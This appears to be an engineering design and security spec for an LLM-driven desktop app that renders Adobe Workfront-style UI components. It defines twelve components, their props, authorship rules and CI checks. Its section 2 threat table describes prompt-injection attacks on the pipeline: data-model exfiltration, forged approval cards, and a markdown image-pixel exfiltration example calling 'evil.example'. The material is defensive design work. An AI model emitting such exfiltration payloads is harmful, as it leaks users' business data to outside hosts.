# PanoPockets — A2UI & Adobe Workfront Spectrum Component Catalog

**Document Owner:** UI Platform Engineering / Security Engineering  
**Applies To:** `panopockets/daemon/agent/a2ui_workfront.py`, `ui/src/a2ui/*`  
**Pinned Protocol Stack:** `@a2ui/react` (`0.17.1`) + `@a2ui/web_core` (`0.18.0`) wrapped behind `ui/src/a2ui/catalog.ts`  
**Companion Docs:** [`PLAN.md`](PLAN.md) · [`SKILL_MD_REFERENCE.md`](SKILL_MD_REFERENCE.md) · [`SECURITY_AND_CONCURRENCY.md`](SECURITY_AND_CONCURRENCY.md)

---

## 1. Architecture: Deterministic Facts, Generative Narrative

PanoPockets achieves **Adobe Workfront / Adobe Spectrum visual parity** *and* **zero business-data hallucination** by strictly separating surface authorship:

```mermaid
flowchart LR
    Cache["Encrypted Local Cache<br/>(Workfront records + org status meta<br/>+ ActionIntent + EscalationEnvelope)"]
    Builders["Deterministic Python Builders<br/>panopockets/daemon/agent/a2ui_workfront.py<br/>(&lt;5ms build, 100% of facts)"]
    LLM["Local LLM (Copilot mode='empty')<br/>Narrative prose + approved view choice ONLY"]
    SSE["Authenticated IPC / fetch-SSE<br/>(Authorization: Bearer, zero URL tokens)"]
    Adapter["ui/src/a2ui/catalog.ts<br/>Zod Validator + URL/Image Guards<br/>(sendDataModel: false)"]
    DOM["12 Locked Workfront Spectrum<br/>& Governance React Components"]

    Cache --> Builders
    LLM -->|"select_a2ui_view + narrative"| Builders
    Builders --> SSE --> Adapter --> DOM
```

### Hard Authoring Contract
1. **Deterministic Python owns 100% of business facts:** `status`, `condition`, `percentComplete`, `plannedCompletionDate`, `projectedCompletionDate`, `plannedHours`, `actualHours`, `owner`, `refNumber`, variance calculations, `ActionIntent` parameters, `EscalationEnvelope` excerpts, and freshness timestamps are populated strictly from authoritative local Python state in **`< 5 ms`** (target cached first paint: **`< 500 ms`**).
2. **LLM owns narrative & layout selection only:** The LLM may call `select_a2ui_view` and supply concise explanatory prose — **never** raw status codes, financial/hour totals, due dates, approval card parameters, or escalation consent text.
3. **Single Version-Pinned Wrapper:** All UI code imports `@a2ui/react` (`0.17.1`) and `@a2ui/web_core` (`0.18.0`) *exclusively* through `ui/src/a2ui/catalog.ts` (verified by a lock compatibility test). Zero raw A2UI primitives leak into feature components.
4. **Modern Web Standards & Accessibility Prerequisite:** Before modifying any `ui/` HTML/CSS/client JS, execute the `modern-web-guidance` skill (`search` + `retrieve`) for accessible dense tables, dialogs/popovers, keyboard navigation, and light/dark themes.

---

## 2. Mandatory A2UI Security Sandbox Rules

Every A2UI payload — whether generated locally **or** returned by Remote Main DeepAgent — must pass **every guard** in `ui/src/a2ui/catalog.ts` before rendering:

| Guard | Enforcement | Threat Mitigated |
|---|---|---|
| **Strict Zod Schema Validation** | Every component type & prop validated against explicit Zod schema (`z.strictObject`); unknown component types and extra props are dropped with a safe fallback notice | Malformed/injected component props, prototype tricks, unknown surface widgets |
| **`sendDataModel: false` Default** | Disabled globally on all A2UI actions; action payloads transmit **only** explicitly allowlisted scalar identifiers (e.g., `{ intent_id, nonce }` or `{ project_id }`) | Accidental or prompt-injected exfiltration of the entire surface data model back to an LLM on click |
| **Zero Arbitrary Remote `Image` URLs** | Remote `http://` / `https://` / `data:` image URLs are **blocked unconditionally**; only bundled local Spectrum icons and initials/monogram avatars render | GET-based prompt-injection exfiltration pixels (`![](https://evil.example/?leak=...)`) |
| **Strict Link Origin Allowlist** | External `<a href>` links are rendered ONLY if scheme is `https:` and hostname is on the signed bundle allowlist (approved Workfront tenant & SharePoint origins); foreign origins render as inert plain text with warning | Phishing, open redirect, and click-driven exfiltration |
| **Component Depth & Node Caps** | Hard caps enforced (`policy.yaml`: `a2ui.max_component_depth: 12`, `a2ui.max_component_count: 250`, plus per-field string length caps) | DoS / UI thread freeze from oversized remote A2UI payloads |
| **Zero Unrestricted Remote Pass-Through** | A2UI surfaces originating from Remote Main DeepAgent undergo **full** re-validation through the exact same local Zod catalog and URL/image guards; remote payloads can **never** render `ActionApprovalCard` or `EscalationConsentCard` | Remote prompt injection forging a local HITL approval card |
| **Daemon-Authored Governance Cards** | `ActionApprovalCard` and `EscalationConsentCard` originate strictly from daemon-signed/internal IPC channels — never from LLM tool output or remote A2UI payloads | Spoofed approval text / clickjacking parameters |

---

## 3. Complete 12-Component Catalog Specification

All **12 components** live under `ui/src/a2ui/` with corresponding deterministic Python builders in `panopockets/daemon/agent/a2ui_workfront.py`.

| # | Component | Category | Data Authority | `sendDataModel` |
|---:|---|---|---|---|
| 1 | `WorkfrontSummaryBar` | Workfront Spectrum | Deterministic cache | `false` |
| 2 | `WorkfrontProjectCard` | Workfront Spectrum | Deterministic cache | `false` |
| 3 | `WorkfrontWorkList` | Workfront Spectrum | Deterministic cache | `false` |
| 4 | `WorkfrontTimeline` | Workfront Spectrum | Deterministic cache | `false` |
| 5 | `WorkfrontApprovalCard` | Workfront Spectrum | Deterministic cache | `false` |
| 6 | `StatusBadge` | Spectrum Atomic | `WorkfrontMetadataAdapter` | `false` |
| 7 | `ConditionLight` | Spectrum Atomic | Deterministic cache | `false` |
| 8 | `ActionApprovalCard` | Governance / HITL | **Daemon-authored ONLY** | `false` (sends `{ intent_id, nonce, decision }` only) |
| 9 | `EscalationConsentCard` | Governance / Privacy | **Daemon-authored ONLY** | `false` (sends `{ envelope_id, nonce, payload_sha256, decision }` only) |
| 10 | `DeepAgentTraceCard` | Remote Escalation | Daemon stream (`Last-Event-ID`) | `false` (sends `{ run_id }` on cancel) |
| 11 | `DatasetDiffCard` | Sync / Freshness | Deterministic T1/T2/T3 diff log | `false` |
| 12 | `WorkIQContextCard` | M365 Cited Context | MCP Proxy (always `trusted=False`) | `false` |

---

### 3.1 `WorkfrontSummaryBar`
- **Purpose:** Top My Work / Home KPI strip giving an immediate health pulse across the user's scoped Workfront datasets.
- **Python Builder:** `build_summary_bar(projects, tasks, approvals, freshness) -> A2UIComponent`
- **Key Props:**
  ```ts
  {
    activeTasksCount: number;
    overdueTasksCount: number;
    atRiskOrTroubleProjectsCount: number;
    pendingApprovalsCount: number;
    plannedHoursTotal: number;
    actualHoursTotal: number;
    freshness: FreshnessMeta; // { lastVerifiedSyncAt, upstreamFreshness, isStale }
  }
  ```
- **Allowed Actions:** Click-to-filter actions emitting explicit scalar filter keys (`filter: "overdue" | "at_risk" | "approvals" | "active_tasks"`) — zero data model echo.
- **Spectrum & A11y:** Crisp KPI tiles with tabular numerals (`font-variant-numeric: tabular-nums`), hairline borders, semantic accent strip only paired with text labels; keyboard-accessible button tiles with `aria-pressed` state.

### 3.2 `WorkfrontProjectCard`
- **Purpose:** Executive single-project summary replicating native Adobe Workfront project headers.
- **Python Builder:** `build_project_card(project, status_meta, freshness) -> A2UIComponent`
- **Key Props:**
  ```ts
  {
    projectId: string;
    referenceNumber: string;
    name: string;
    portfolioName?: string;
    programName?: string;
    ownerName: string;
    ownerInitials: string;       // local initials avatar ONLY (no remote image URL)
    condition: ConditionMeta;    // rendered via <ConditionLight />
    status: StatusMeta;          // rendered via <StatusBadge />
    percentComplete: number;     // clamped 0..100
    plannedCompletionDate?: string;
    projectedCompletionDate?: string;
    varianceDays?: number;       // deterministically computed (>0 = late)
    plannedHours?: number;
    actualHours?: number;
    workfrontUrl?: string;       // origin-allowlisted https link ONLY
    freshness: FreshnessMeta;
  }
  ```
- **Spectrum & A11y:** Portfolio → Program breadcrumb (`aria-label="Breadcrumb"`), `Ref #` monospace chip, `<meter>` / `role="progressbar"` with `aria-valuenow`, explicit variance text (`+4 days behind` / `On schedule`), and color+icon+text `<ConditionLight>`.

### 3.3 `WorkfrontWorkList`
- **Purpose:** High-density sortable/filterable Adobe Workfront table supporting Tasks, Issues, and Projects (virtualized for large lists).
- **Python Builder:** `build_work_list(items, entity_kind, status_map, freshness) -> A2UIComponent`
- **Key Props:**
  ```ts
  {
    title: string;
    entityKind: "project" | "task" | "issue" | "mixed";
    rows: Array<{
      id: string;
      referenceNumber?: string;
      name: string;
      parentName?: string;
      condition: ConditionMeta;
      status: StatusMeta;
      priority: "Low" | "Normal" | "High" | "Urgent" | string;
      dueDate?: string;
      varianceDays?: number;
      assigneeName?: string;
      percentComplete?: number;
      workfrontUrl?: string;     // origin-allowlisted
    }>;
    freshness: FreshnessMeta;
  }
  ```
- **Allowed Actions:** Local sort/filter state + row inspection drawer (`select_entity` sending `{ entity_kind, entity_id }` only).
- **Spectrum & A11y:** Native semantic `<table>` / ARIA grid with `scope="col"`, `aria-sort`, sticky header, keyboard row focus, compact Spectrum density, inline `ConditionLight` + `StatusBadge`, horizontal overflow containment on narrow viewports.

### 3.4 `WorkfrontTimeline`
- **Purpose:** Deterministic Gantt / milestone schedule bar chart comparing **Planned** vs **Projected** date spans.
- **Python Builder:** `build_timeline(items, today_iso, freshness) -> A2UIComponent`
- **Key Props:**
  ```ts
  {
    title: string;
    windowStart: string;         // ISO date
    windowEnd: string;           // ISO date
    todayIso: string;            // vertical "Today" marker
    bars: Array<{
      id: string;
      label: string;
      plannedStart: string;
      plannedEnd: string;
      projectedStart?: string;
      projectedEnd?: string;
      condition: ConditionMeta;
      percentComplete: number;
      isOverdue: boolean;
    }>;
    freshness: FreshnessMeta;
  }
  ```
- **Spectrum & A11y:** Distinct visual tracks for Planned (outlined/muted) vs Projected (filled), overdue critical-path callout with icon + text (not color-only), and full accessible text summary (`aria-label` describing start, end, and variance days) for screen readers.

### 3.5 `WorkfrontApprovalCard`
- **Purpose:** Displays pending Workfront approval metadata clearly (**read-only in v1**; mock HITL approvals test through `ActionApprovalCard`).
- **Python Builder:** `build_approval_card(approval, target_meta, freshness) -> A2UIComponent`
- **Key Props:**
  ```ts
  {
    approvalId: string;
    targetObjectCode: "PROJ" | "TASK" | "OPTASK" | string;
    targetId: string;
    targetName: string;
    approverRole: string;
    requesterName: string;
    decisionDeadline?: string;
    isOverdue: boolean;
    status: StatusMeta;
    summaryNote?: string;        // badged untrusted if free-text comment
    workfrontUrl?: string;       // origin-allowlisted
    readOnlyV1: true;
  }
  ```
- **Security Note:** Never embeds live Workfront approve/reject mutation buttons in Hardened v1.

### 3.6 `StatusBadge` (Atomic Spectrum Primitive)
- **Purpose:** Subtle Spectrum pill displaying a **dynamic org/group custom Workfront status** (zero hardcoded `CUR`/`INP`/`CPL` maps in UI!).
- **Backed By:** `WorkfrontMetadataAdapter` returning:
  ```ts
  {
    code: string;                // raw tenant status code (e.g., "AWF", "REV", "ONH")
    label: string;               // tenant-localized label (e.g., "Awaiting Feedback")
    equatesWith: "CUR" | "INP" | "PLN" | "ONH" | "CPL" | "DED" | string;
    colorToken: "blue" | "green" | "amber" | "red" | "gray" | "purple";
  }
  ```
- **Spectrum & A11y:** Semantic pill background + contrasting border/text meeting WCAG AA (≥ 4.5:1), always showing the full human-readable `label`.

### 3.7 `ConditionLight` (Atomic Spectrum Primitive)
- **Purpose:** Signature Adobe Workfront health indicator.
- **Invariant:** **NEVER color-only!** Always combines **color + distinct geometric icon + explicit text label**.
- **Mapping:**
  | Condition | Color Token | Icon Shape | Explicit Accessible Text Label |
  |---|---|---|---|
  | `ON` / `On Target` | Green (Spectrum positive) | Filled circle / check | `On Target` |
  | `AR` / `At Risk` | Amber (Spectrum notice) | Warning triangle | `At Risk` |
  | `IT` / `In Trouble` | Red (Spectrum negative) | Diamond / alert octagon | `In Trouble` |
  | Unknown | Neutral gray | Hollow circle / dash | `Unknown` |

### 3.8 `ActionApprovalCard` *(Daemon-Authored Trusted HITL Card)*
- **Purpose:** Nonce-bound human-in-the-loop approval gate backed by `ActionAuthorizer`.
- **Authorship Rule:** **Built strictly by the daemon from immutable `ActionIntent`** — never from LLM prose or remote A2UI payloads.
- **Key Props:**
  ```ts
  {
    intentId: string;
    nonce: string;               // CSPRNG single-use nonce
    principalId: string;         // bound opaque principal ID
    actionType: string;
    targetLabel: string;
    targetRevision: string;
    canonicalParams: Record<string, string | number | boolean | null>;
    paramsSha256: string;
    expiresAt: string;           // live countdown; buttons disable on expiry
    isMockAction: boolean;       // explicit badge in v1 PoC
  }
  ```
- **Allowed Actions:** `approve` / `reject` transmitting strictly `{ intent_id, nonce, params_sha256, decision }`. Consumed single-use; replaying fails deterministically.

### 3.9 `EscalationConsentCard` *(Daemon-Authored 3-Point Privacy Gate)*
- **Purpose:** Implements **Point 2** of the mandatory 3-point Remote Main DeepAgent escalation contract.
- **Authorship Rule:** **Built strictly by the daemon from redacted `EscalationEnvelope`** — never model-authored prose.
- **Key Props:**
  ```ts
  {
    envelopeId: string;
    nonce: string;
    destination: string;         // e.g., "Remote Main DeepAgent"
    sources: Array<{
      sourceType: "WORKFRONT" | "M365_WORKIQ" | "LOCAL_FILE";
      label: string;
      idOrFilename: string;
      classification: "Public" | "Internal" | "Confidential" | "Restricted";
      tainted: boolean;
    }>;
    byteCount: number;           // hard cap <= 16384
    maxBytes: number;            // 16384
    payloadSha256: string;
    redactionsApplied: number;
    taintedTurn: boolean;        // forces explicit fresh-consent callout
    blockedByDlp: boolean;       // disables Approve when Confidential+ detected
    redactedPreviewJson: string; // expandable exact outgoing payload
    expiresAt: string;
  }
  ```
- **Security Guarantee:** If `blockedByDlp` is `true` (`Confidential+`), the **Approve** button is disabled and un-overridable.

### 3.10 `DeepAgentTraceCard`
- **Purpose:** Live resumable progress card for detached Remote Main DeepAgent runs (`deepagent_bridge.py`).
- **Key Props:**
  ```ts
  {
    runId: string;
    threadId: string;
    status: "queued" | "running" | "reconnecting" | "completed" | "failed" | "cancelled";
    lastEventId?: string;
    steps: Array<{
      stepId: string;
      label: string;             // high-level subagent step name (NO raw hidden prompts!)
      state: "pending" | "active" | "done" | "error";
      timestampUtc: string;
    }>;
    evidenceCitations: Array<{ label: string; url?: string }>;
    reconnectAttempt?: number;
  }
  ```
- **Allowed Actions:** `cancel_run` sending `{ run_id }` only. Never displays hidden system prompts, chain-of-thought secrets, or Copilot tokens.

### 3.11 `DatasetDiffCard`
- **Purpose:** Compact delta timeline showing what T1/T1b/T2/T3 polling detected so freshness and deletions are auditable at a glance.
- **Key Props:**
  ```ts
  {
    datasetId: string;
    freshness: FreshnessMeta;
    changes: Array<{
      diffId: string;
      changeType: "CREATED" | "UPDATED" | "TOMBSTONE";
      entityType: string;
      entityId: string;
      summary: string;           // deterministic field delta (e.g., "condition: On Target → At Risk")
      detectedAt: string;
      tier: "T1" | "T1b" | "T2" | "T3" | "RECONCILE";
    }>;
  }
  ```
- **Visual Spec:** Distinct icon+label chips for `CREATED`, `UPDATED`, and `TOMBSTONE` (explicitly noting purged local records when hard-deleted, unassigned, or permission-revoked).

### 3.12 `WorkIQContextCard`
- **Purpose:** Cited Microsoft 365 context summary (Outlook email/event, Teams thread, SharePoint doc) returned via the Python MCP Policy Proxy.
- **Key Props:**
  ```ts
  {
    itemKind: "email" | "calendar_event" | "teams_message" | "sharepoint_doc";
    title: string;
    excerpt: string;             // truncated by MCP Policy Proxy; rendered as inert plain text
    senderOrAuthor?: string;
    timestampUtc: string;
    provenanceSource: "M365_WORKIQ";
    trusted: false;              // ALWAYS false — explicit "Untrusted External Content" badge
    sourceUrl?: string;          // SharePoint/M365 origin-allowlisted https link ONLY
  }
  ```
- **Security Guarantee:** Escaped plain-text rendering only (never `dangerouslySetInnerHTML`), accompanied by a visible **Untrusted External Content** indicator so employees understand why downstream escalations trigger consent cards.

---

## 4. Freshness Transparency Contract

Every Workfront data surface and the persistent top Freshness Strip show **both** timestamps explicitly:
1. **Last Verified Sync:** Timestamp of the most recent verified T1/T2 poll completing against the server.
2. **Upstream Freshness:** Honest age/state badge (`Live (< 90s)`, `Delayed`, `Throttled (429)`, `Offline Read-Only`, `Re-auth Required`).

PanoPockets **never** hides stale/offline state or portrays cached records as live when the laptop has been asleep, offline, throttled, or degraded past `timestamp.expires_at`.

---

## 5. Locked UI Chrome Boundaries (Zero End-User Configuration)

The React 19 + Vite shell (`ui/src/components/`) provides strictly:
- **Sign-In Gate** displaying all **4 bound auth statuses** (Corporate Automation Auth, GitHub Copilot, Microsoft Entra/Work IQ, Remote Main DeepAgent).
- **Multi-Thread Chat + Generative A2UI Canvas**.
- **Live 1-Min Freshness Strip**.
- **Proactive Alerts Drawer**.
- **Explicit Workspace Picker** (`~/PanoPockets Workspace/`, read-only default) & **Per-Turn Drag-and-Drop File Attach**.

**Explicitly Absent:** Zero settings screens, zero skill editors, zero endpoint/URL configuration fields, zero API key inputs, zero local mock toggles.

---

## 6. Verification Checklist (Phase 7 & CI)

- [ ] `npx tsc --noEmit` and `npm run build` succeed with zero TypeScript errors.
- [ ] Catalog guard unit tests prove: `sendDataModel: false` enforced, remote `Image` URLs blocked, foreign `<a href>` origins neutralized, unknown components rejected, depth/count caps enforced.
- [ ] Every `ConditionLight` instance renders icon + color + explicit text label.
- [ ] Dynamic custom Workfront statuses (`AWF`, `REV`, `ONH`) render via `WorkfrontMetadataAdapter` without hardcoded maps.
- [ ] `ActionApprovalCard` and `EscalationConsentCard` reject forged LLM/remote payloads and disable Approve when expired or `blockedByDlp: true`.
- [ ] Keyboard navigation (Tab, Shift+Tab, Enter, Space, Arrow keys in tables, Escape in drawers) and WCAG AA contrast checked in both light and dark modes.
- [ ] Zero tokens in SSE query strings (`Authorization: Bearer` over `fetch` streaming verified in client tests).
